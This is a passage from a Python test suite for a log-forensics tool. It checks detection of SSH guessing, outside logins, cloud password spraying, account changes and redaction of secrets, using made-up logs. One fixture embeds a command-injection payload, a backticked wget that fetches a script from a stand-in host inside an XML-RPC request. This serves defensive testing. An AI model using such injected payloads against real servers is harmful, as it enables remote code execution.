        one = b"".join(f"Mar 11 01:{i:02d}:12 web1 sshd[{900 + i}]: Failed password for root from {FAR} port {5000 + i} ssh2\n".encode() for i in range(20))
        two = f"Mar 11 01:30:12 db2 sshd[950]: Accepted password for root from {FAR} port 5100 ssh2\n".encode()
        _, by, _ = self.found({"all.txt": one + two})
        self.assertNotIn("ev-ssh-guessed", by)
        self.assertIn("ev-ssh-outside", by)

    def test_a_folder_for_each_machine(self):
        files = {f"server/log/{m}/{p}.log": server(m) for m in ("web1", "db2") for p in ("sshd",)}
        evidence, _, (tool,) = self.found({"case.zip": zipped(files)}, ["tool", {"tool": "signins", "q": "On db2"}])
        self.assertEqual(self.kinds(evidence), {"linux": 2})
        self.assertGreater(tool["total"], 0)

    def test_what_the_log_server_has_of_this_machine_is_told_once(self):
        files = {"var/log/auth.log": server("web1"), "from-the-server/all.log": server("web1", "db2")}
        _, _, (tool,) = self.found(files, ["tool", {"tool": "signins", "q": "Signed in over SSH"}])
        self.assertEqual(sorted(("On db2" in json.dumps(r)) for r in tool["rows"]), [False, True])

    def test_the_newer_way_to_write_a_line(self):
        lines = "".join([f"<38>1 2026-03-11T01:{i:02d}:12.003Z web1.example sshd {900 + i} - - Failed password for root from {FAR} port 5000 ssh2\n" for i in range(12)]
                        + [f"<38>1 2026-03-11T01:30:12Z web1.example sshd 950 ID47 [x@1 a=\"b]c\"] Accepted publickey for root from {FAR} port 5100 ssh2\n"]).encode()
        _, by, _ = self.found({"all.txt": lines})
        self.assertIn("On web1.example. From", by["ev-ssh-guessed"]["event"]["detail"])

    def test_one_file_with_a_firewall_and_a_linux_machine_in_it(self):
        both = b"".join(a + b"\n" + b + b"\n" for a, b in zip(firewall(41).splitlines(), server("web1", "db2").splitlines()))
        evidence, by, _ = self.found({"everything.txt": both})
        self.assertEqual(self.kinds(evidence), {"firewall": 1, "linux": 1})
        self.assertTrue({"ev-ssh-guessed", "ev-fw-in"} <= set(by), sorted(by))

    def test_the_names_of_the_machines_are_hidden_from_an_ai(self):
        _, (text,) = self.open({"all.txt": server("backuphost", "salesbox")}, [["aiExport", {"name": "x", "hide": True}]])
        for name in ("backuphost", "salesbox"):
            self.assertNotIn(name, json.dumps(text["text"] if "text" in text else text))

    def test_one_password_used_from_many_places(self):
        row = lambda day, ip, who="test", how="password": f"Mar {day:2d} 04:09:12 combo sshd[95{day}]: Accepted {how} for {who} from {ip} port 5100 ssh2\n"
        far = ["203.0.113.5", "198.51.100.7", "192.0.2.9", "8.8.4.4", "9.9.9.9", "1.1.1.1"]
        many = lambda text: [f["event"]["detail"] for f in self.open({"all.txt": text.encode()}, [["findings"]])[1][0]["findings"] if f["rule"] == "ev-ssh-many"]
        told = many("".join(row(i + 2, ip) for i, ip in enumerate(far)))
        self.assertEqual(len(told), 1)
        self.assertIn("In all 6 addresses", told[0])
        self.assertEqual(many("".join(row(i + 2, ip) for i, ip in enumerate(far[:4]))), [], "four places are one person's")
        self.assertEqual(many("".join(row(i + 2, ip, how="publickey") for i, ip in enumerate(far))), [], "a key is not guessed")
        self.assertEqual(many("".join(row(i + 2, ip, who=f"user{i}") for i, ip in enumerate(far))), [])
        self.assertEqual(many("".join(row(i + 2, f"203.0.113.{i}") for i in range(9))), [], "one provider")

    def test_what_a_package_does_to_its_own_account_is_ordinary(self):
        def calm(*lines):
            text = "".join(f"Mar 11 01:00:{12 + i} web1 {line}\n" for i, line in enumerate(lines))
            found = self.open({"var/log/auth.log": text.encode()}, [["findings"]])[1][0]["findings"]
            return sorted((f["event"]["what"], bool(f["calm"])) for f in found if f["rule"] == "ev-account")
        made = "useradd[90]: new user: name=pgsql, UID=112, GID=118, home=/var/lib/pgsql, shell=/usr/sbin/nologin"
        lock, group = "usermod[95]: change user 'pgsql' password", "gpasswd[97]: user pgsql added by root to group ssl-cert"
        self.assertEqual([("Password changed", True), ("Put in the group ssl-cert", True)], calm(made, lock, group))
        self.assertEqual([("Password changed", False)], calm(lock))
        self.assertEqual([("Password changed", False)], calm(made, "passwd[95]: pam_unix(passwd:chauthtok): password changed for pgsql"), "somebody gave it a password")
        self.assertEqual([False], [c for what, c in calm(made, "gpasswd[97]: user pgsql added by root to group sudo")])
        self.assertEqual([("A service's account can now be signed in to", False)], calm("usermod[99]: change user 'www-data' shell from '/usr/sbin/nologin' to '/bin/bash'"))

    def test_telnet_and_ftp(self):
        lines = (f"Mar 11 01:00:12 old in.telnetd[680]: connect from {FAR}\nMar 11 01:00:20 old login: LOGIN ON 2 BY fred FROM far.example\n"
                 f"Mar 11 01:02:12 old ftpd[720]: FTP LOGIN FROM far.example [{FAR}], fred\nMar 11 01:03:12 old ftpd[721]: ANONYMOUS FTP LOGIN FROM far.example [{FAR}], secret@example\n").encode()
        _, (found, tool) = self.open({"var/log/secure": lines}, [["findings"], ["tool", {"tool": "signins"}]])
        by = {f["rule"] for f in found["findings"]}
        self.assertTrue({"ev-nix-plain", "ev-ssh-outside"} <= by, by)
        self.assertNotIn("secret@example", json.dumps([found, tool]))
        self.assertIn(f"From {FAR}, on 2", json.dumps(tool))


def sign_in(minute: int, who: str, ip: str, ok: bool) -> dict:
    """A sign-in to the AWS console, as CloudTrail writes it."""
    return {"eventVersion": "1.08", "userIdentity": {"type": "IAMUser", "accountId": "123456789012", "userName": who, "arn": f"arn:aws:iam::123456789012:user/{who}"},
            "eventTime": f"2026-03-11T{9 + minute // 60:02d}:{minute % 60:02d}:00Z", "eventSource": "signin.amazonaws.com", "eventName": "ConsoleLogin", "awsRegion": "us-east-1", "sourceIPAddress": ip,
            "userAgent": "Mozilla/5.0", "responseElements": {"ConsoleLogin": "Success" if ok else "Failure"}, "additionalEventData": {"MFAUsed": "Yes"}, "eventType": "AwsConsoleSignIn", **({} if ok else {"errorMessage": "Failed authentication"})}


class LargeLogInAnArchive(Case):
    def test_a_log_too_large_to_keep_at_first(self):
        # Nine megabytes with a name that says nothing, in an archive that can only be read from start to end.
        log = firewall(10) + b"".join(b"Mar 11 09:%02d:%02d fw kernel: nothing to see on line %07d of this log, which is long\n" % (i // 60 % 60, i % 60, i) for i in range(110000))
        self.assertGreater(len(log), 9_000_000)
        box = io.BytesIO()
        with tarfile.open(fileobj=box, mode="w:gz") as t:
            for name, body in (("export/readme.txt", b"made up\n"), ("export/thursday.log", log)):
                info = tarfile.TarInfo(name)
                info.size = len(body)
                t.addfile(info, io.BytesIO(body))
        _, (evidence,) = self.open({"export.tar.gz": box.getvalue()}, [["evidence"]])
        self.assertEqual([(f["kind"], f["name"]) for f in evidence["more"]["files"] if f["kind"] == "firewall"], [("firewall", "thursday.log")])


class CommandsSentToAWebSite(Case):
    """An audit log says what was sent and what came back. A command every page refused is no strong finding."""

    def log(self, *statuses: int) -> bytes:
        rows = []
        for i, status in enumerate(statuses):
            rows += [f"--abcde{i:03d}-A--", f"[11/Mar/2026:09:{i:02d}:00 +0000] Made{i:03d}Up {FAR} 43790 {NEAR} 80", f"--abcde{i:03d}-B--",
                     "POST /xmlrpc.php HTTP/1.1", "Host: www.example.com", "", f"--abcde{i:03d}-C--", f"<value>`wget http://192.0.2.{i + 1}/made-up.sh`</value>",
                     f"--abcde{i:03d}-F--", f"HTTP/1.1 {status} Said", "Content-Type: text/html", "", f"--abcde{i:03d}-Z--", ""]
        return "\n".join(rows).encode()

    def rules(self, *statuses: int) -> list[str]:
        _, (found,) = self.open({"modsec_audit.log": self.log(*statuses)}, [["findings"]])
        return sorted(f["rule"] for f in found["findings"] if f["rule"].startswith("ev-web-sent"))

    def test_refused_and_not_refused(self):
        self.assertEqual(["ev-web-sent-refused"], self.rules(404, 403, 404))
        self.assertEqual(["ev-web-sent"], self.rules(200))
        self.assertEqual(["ev-web-sent", "ev-web-sent-refused"], self.rules(404, 200, 404))
        # A server's own error is often what a command that did run leaves.
        self.assertEqual(["ev-web-sent"], self.rules(500))


class FilesGivenByHand(Case):
    """Files dropped one after another: the same one again, another of the same name, an archive in an archive, and too many."""

    def test_one_file_given_twice_is_read_once(self):
        summary, (found,) = self.open([("gate.log", firewall()), ("gate.log", firewall())], [["findings"]])
        _, (once,) = self.open({"gate.log": firewall()}, [["findings"]])
        self.assertEqual([(f["key"], f["event"]["detail"]) for f in once["findings"]], [(f["key"], f["event"]["detail"]) for f in found["findings"]])
        self.assertTrue(once["findings"])
        self.assertIn("One file was given twice, and is read once.", summary["warnings"])

    def test_two_files_of_one_name_are_two(self):
        # The firewalls of two offices export under the same name. The address one of them let in is in the other as well.
        _, (found, files) = self.open([("gate.log", firewall()), ("gate.log", firewall(41))], [["findings"], ["tool", {"tool": "collected"}]])
        self.assertEqual({"gate.log", "gate (2).log"}, {r["name"] for r in files["rows"]})
        self.assertEqual(2, len({r["open"] for r in files["rows"]}))
        self.assertTrue(any({x["from"], f["event"]["from"].split(",")[0]} == {"gate.log", "gate (2).log"} for f in found["findings"] for x in f.get("crossed", [])))

    def test_two_archives_with_a_file_of_the_same_name(self):
        _, (files,) = self.open([("north.zip", zipped({"gate.log": firewall()})), ("south.zip", zipped({"gate.log": firewall(41)}))], [["tool", {"tool": "collected"}]])
        self.assertEqual({"gate.log", "gate (2).log"}, {r["name"] for r in files["rows"]})

    def test_an_archive_in_an_archive_somebody_opened(self):
        inner = zipped({"odd.log": odd_log()})
        for _ in range(3):
            inner = zipped({"deeper.zip": inner, "note.txt": b"made up\n"})
        case, wanted, seen = {"case.zip": inner, "other.log": odd_log(70)}, [], []
        for _ in range(4):
            _, (rows, files) = self.open(case, [["tool", {"tool": "unread"}], ["tool", {"tool": "collected"}]], choices={"open": wanted})
            seen = [r["name"] for r in files["rows"]]
            more = [a["open"] for r in rows["rows"] for a in r["acts"] if "open" in a]
            if not more:
                break
            self.assertFalse(set(more) & set(wanted), "an archive that was asked for is still closed")
            wanted += more
        self.assertIn("odd.log", seen)

    def test_every_file_that_failed_keeps_its_reason(self):
        broken = {f"auth.log.{i}.gz": gzip.compress(sshd() + b"%d" % i)[:60] for i in range(1, 31)}
        _, (evidence, rows) = self.open({**broken, "gate.log": firewall()}, [["evidence"], ["tool", {"tool": "unread"}]], choices=None)
        self.assertEqual((20, 10), (len(evidence["failed"]), evidence["failedMore"]))
        self.assertEqual(30, len(rows["rows"]))
        self.assertEqual({evidence["failed"][0]["why"]}, {r["cells"][2] for r in rows["rows"]})

    def test_too_many_of_one_kind_is_said(self):
        summary, (rows,) = self.open({f"program{i:03d}.log": odd_log(3) + b"%d\n" % i for i in range(505)}, [["tool", {"tool": "unread"}]])
        read = [w for w in summary["warnings"] if "at once" in w]
        self.assertEqual(1, len(read), summary["warnings"])
        self.assertTrue(rows["rows"])
        self.assertTrue(all("Nobody looked into it" in r["cells"][2] for r in rows["rows"]), rows["rows"][0])


class PartsOfOneLog(Case):
    """A cloud service writes its log as a small file for each few minutes. They are read as one."""

    def test_a_log_in_parts_is_not_also_in_itself(self):
        root = {"type": "Root", "accountId": "123456789012", "arn": "arn:aws:iam::123456789012:root"}
        files = {f"123456789012_CloudTrail_us-east-1_20260311T{9 + i:02d}05Z_abc{i}.json": json.dumps({"Records": [{**sign_in(i * 60, "root", FAR, True), "userIdentity": root}]}).encode() for i in range(3)}
        _, (found,) = self.open(files, [["findings"]])
        self.assertTrue(found["findings"])
        self.assertEqual([], [f["crossed"] for f in found["findings"] if f.get("crossed")])

    def trail(self) -> dict[str, bytes]:
        """One wrong password on each of 24 accounts, five minutes apart, and then one that worked: one record in each file."""
        out = {}
        for i in range(25):
            rec = sign_in(i * 5, f"user{i:02d}", FAR, i == 24)
            name = f"AWSLogs/123456789012/CloudTrail/{'us-east-1' if i % 2 else 'eu-west-2'}/2026/03/11/123456789012_CloudTrail_{'us-east-1' if i % 2 else 'eu-west-2'}_20260311T{9 + i * 5 // 60:02d}{i * 5 % 60:02d}Z_AbCd{i:04d}.json.gz"
            out[name] = gzip.compress(json.dumps({"Records": [sign_in(i * 5, "robot", "10.0.0.9", True), rec]}).encode())
        return out

    def test_what_only_shows_over_many_files(self):
        files = self.trail()
        _, (evidence, found) = self.open({"trail.zip": zipped(files)}, [["evidence"], ["findings"]])
        (one,) = evidence["more"]["files"]
        self.assertEqual((one["kind"], one["records"], one["name"]), ("cloud", 50, "CloudTrail, 25 files"))
        self.assertEqual(evidence["kinds"]["cloud"]["read"], 25)
        sprayed = [f for f in found["findings"] if f["rule"] in ("ev-cloud-password-in", "ev-cloud-password-tried")]
        self.assertEqual(len(sprayed), 1, [f["rule"] for f in found["findings"]])
        self.assertIn(FAR, json.dumps(sprayed[0]["event"]))
        # It says which of the files, and where in that one.
        self.assertRegex(sprayed[0]["event"]["from"], r"_AbCd\d{4}\.json\.gz, record 2$")

    def test_the_same_whether_in_one_file_or_many(self):
        files = self.trail()
        records = [r for name in sorted(files, key=lambda n: n[-24:]) for r in json.loads(gzip.decompress(files[name]))["Records"]]
        _, (many,) = self.open({"trail.zip": zipped(files)}, [["findings"]])
        _, (one,) = self.open({"trail.json": json.dumps({"Records": records}).encode()}, [["findings"]])
        told = lambda got: sorted((f["rule"], f["when"], f["event"]["what"], f["event"]["detail"]) for f in got["findings"])
        self.assertEqual(told(many), told(one))

    def test_flow_logs_of_a_network_and_a_file_that_is_damaged(self):
        head = "version account-id interface-id srcaddr dstaddr srcport dstport protocol packets bytes start end action log-status\n"
        files = {}
        for i in range(20):
            t = 1773219600 + i * 600
            body = head + f"2 123456789012 eni-0a1b2c3d {FAR} {NEAR} {40000 + i} 3389 6 20 4000 {t} {t + 60} ACCEPT OK\n" + f"2 123456789012 eni-0a1b2c3d {NEAR} 198.51.100.9 {50000 + i} 443 6 9 900 {t + 5} {t + 9} ACCEPT OK\n"
            files[f"flows/AWSLogs/123456789012/vpcflowlogs/eu-west-2/2026/03/11/123456789012_vpcflowlogs_eu-west-2_fl-0a1b2c3d_20260311T{9 + i // 6:02d}{i % 6 * 10:02d}Z_{i:08x}.log.gz"] = gzip.compress(body.encode()) if i != 7 else gzip.compress(body.encode())[:40]
        _, (evidence, found) = self.open({"flows.zip": zipped(files)}, [["evidence"], ["findings"]])
        (one,) = [f for f in evidence["more"]["files"] if f["kind"] == "firewall"]
        self.assertEqual(one["name"], "vpcflowlogs, 20 files")
        self.assertGreaterEqual(one["records"], 38)
        rules = {f["rule"]: f for f in found["findings"]}
        self.assertIn("ev-fw-in", rules)
        self.assertRegex(rules["ev-fw-in"]["event"]["from"], r"\.log\.gz, first on line 2$")

    def test_files_that_are_no_parts_stay_apart(self):
        files = {f"site/2026-03-{d:02d}/fw.log": firewall(10) for d in (1, 2, 3)}
        _, (evidence,) = self.open({"logs.zip": zipped(files)}, [["evidence"]])
        self.assertEqual(sorted((f["kind"], f["name"]) for f in evidence["more"]["files"]), [("firewall", "fw.log")] * 3)


class AskedFor(Case):
    """Files that were not read, one read as a log, and an archive looked into."""

    def zip(self, more: dict[str, bytes] | None = None) -> bytes:
        body = "0|/etc/passwd|1|-rw-r--r--|0|0|100|1773200000|1773200000|1773200000|0\n".encode()
        return zipped({"uac/bodyfile/bodyfile.txt": body, "uac/var/log/auth.log": sshd(), "uac/opt/thing/jobs.dat": odd_log(), "uac/opt/thing/old.zip": zipped({"logs/gate.txt": firewall()}), "uac/opt/thing/readme.md": b"# About\n", **(more or {})})

    def unread(self, answer: dict) -> dict:
        return {row["name"]: row for row in answer["rows"]}

    def test_what_was_not_read_is_listed(self):
        _, (evidence, kit, table) = self.open({"case.zip": self.zip()}, [["evidence"], ["toolkit"], ["tool", {"tool": "unread"}]])
        rows = self.unread(table)
        self.assertEqual(evidence["kinds"]["anylog"]["read"], 0)
        self.assertEqual(evidence["unread"], len(rows))
        self.assertEqual([rows["jobs.dat"]["cells"][1], rows["old.zip"]["cells"][1]], ["A log", "An archive"])
        self.assertEqual([a["words"] for a in rows["old.zip"]["acts"]], ["Look inside"])
        self.assertNotIn("auth.log", rows)
        # What looks like a log can be opened as a table at once.
        self.assertTrue(rows["jobs.dat"]["open"])

    def test_one_is_read_when_somebody_says_what_it_is(self):
        _, (table,) = self.open({"case.zip": self.zip()}, [["tool", {"tool": "unread"}]])
        rows = self.unread(table)
        log = next(a for a in rows["jobs.dat"]["acts"] if a["as"] == "anylog")
        _, (evidence, after) = self.open({"case.zip": self.zip()}, [["evidence"], ["tool", {"tool": "unread"}]], choices={"as": {str(log["mark"]): "anylog"}, "open": [rows["old.zip"]["acts"][0]["open"]]})
        self.assertEqual((evidence["kinds"]["anylog"]["read"], evidence["kinds"]["firewall"]["read"], evidence["kinds"]["linux"]["read"]), (1, 1, 1))
        self.assertNotIn("jobs.dat", self.unread(after))
        self.assertNotIn("old.zip", self.unread(after))

    def test_a_file_that_is_not_what_somebody_said(self):
        _, (table,) = self.open({"case.zip": self.zip()}, [["tool", {"tool": "unread"}]])
        mark = self.unread(table)["jobs.dat"]["acts"][0]["mark"]
        _, (evidence,) = self.open({"case.zip": self.zip()}, [["evidence"]], choices={"as": {str(mark): "device"}})
        self.assertIn("not the settings or support file of a firewall", " ".join(f["why"] for f in evidence["failed"]))

    def test_an_archive_with_a_collection_of_its_own_stays_closed(self):
        other = tarred({"uac/bodyfile/bodyfile.txt": b"0|/etc/passwd|1|-rw-r--r--|0|0|100|1773200000|1773200000|1773200000|0\n", "uac/[root]/var/log/auth.log": sshd("root", "198.51.100.9")})
        data = self.zip({"uac/opt/thing/web2.tar": other})
        _, (table,) = self.open({"case.zip": data}, [["tool", {"tool": "unread"}]])
        rows = self.unread(table)
        if "web2.tar" not in rows:
            self.skipTest("It was opened by itself")
        summary, (events,) = self.open({"case.zip": data}, [["tool", {"tool": "signins"}]], choices={"open": [rows["web2.tar"]["acts"][0]["open"]]})
        self.assertIn("a collection of its own", " ".join(summary["warnings"]))
        self.assertNotIn("198.51.100.9", json.dumps(events))

    def test_nothing_with_passwords_in_it_can_be_asked_for(self):
        data = zipped({"uac/var/log/auth.log": sshd(), "uac/[root]/etc/shadow": b"root:made-up:19000:0:99999:7:::\n", "uac/live_response/process/proc/77/environ.txt": b"HOME=/root\nTOKEN=made-up\n"})
        _, (table,) = self.open({"case.zip": data}, [["tool", {"tool": "unread"}]])
        self.assertEqual([r for r in self.unread(table) if r in ("shadow", "environ.txt")], [])
        # A number made by hand for it changes nothing.
        _, (marks,) = self.open({"case.zip": data}, [["tool", {"tool": "collected", "limit": 50}]])
        self.assertTrue(all("open" not in r for r in marks["rows"] if r["name"] in ("shadow", "environ.txt")))

    def test_choices_from_anywhere_do_no_harm(self):
        for choices in ({"as": {"x": "anylog", "12": "constructor"}, "open": ["x", None, 1.5]}, {"as": [], "open": {}}, "text", {"open": [9007199254740993]}):
            _, (evidence,) = self.open({"case.zip": self.zip()}, [["evidence"]], choices=choices)
            self.assertEqual(evidence["kinds"]["linux"]["read"], 1)

    def test_marks_come_along_when_more_is_added(self):
        files = {"var/log/auth.log": sshd()}
        _, (found,) = self.open(files, [["findings"]])
        key = str(found["findings"][0]["key"])
        _, (_, review) = self.open(files, [["mark", {"key": found["findings"][0]["key"], "as": "relevant", "why": "seen before"}], ["review", {"name": "", "dates": None}]])
        _, (put, after) = self.open({**files, "gate.txt": firewall()}, [["restore", {"text": review, "sure": True}], ["findings"]])
        self.assertEqual(put["relevant"], 1)
        self.assertEqual(after["relevant"][key][1], "seen before")


if __name__ == "__main__":
    unittest.main()
